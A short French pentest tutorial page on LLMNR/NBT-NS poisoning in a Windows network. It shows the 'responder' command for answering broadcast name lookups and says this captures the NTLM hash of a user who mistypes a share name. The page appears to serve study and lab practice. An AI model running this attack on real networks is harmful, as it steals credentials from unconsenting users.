---
icon: brain
---

# LLMNR / NBT-NS Poisoning

Si l’accès se fait avec un nom valide, la résolution passe d’abord par le DNS du contrôleur de domaine.

{% code overflow="wrap" %}
```bash
dir \\WS01\c$
```
{% endcode %}

Si le nom n’existe pas, Windows tente ensuite une résolution via `LLMNR` ou `NBT-NS` en broadcast.

{% code overflow="wrap" %}
```bash
dir \\test\c$
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3326).png" alt=""><figcaption></figcaption></figure>

Depuis Linux, nous pouvons écouter ces requêtes et répondre avec `Responder`.

{% code overflow="wrap" %}
```bash
sudo responder -I ens33
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3327).png" alt=""><figcaption></figcaption></figure>

Si une victime saisit un mauvais nom de partage, la requête tombe alors sur notre machine.

{% code overflow="wrap" %}
```bash
dir \\test\c$
```
{% endcode %}

Nous récupérons alors le hash NTLM du compte qui tente la connexion.

<figure><img src="../../.gitbook/assets/image (3328).png" alt=""><figcaption></figcaption></figure>
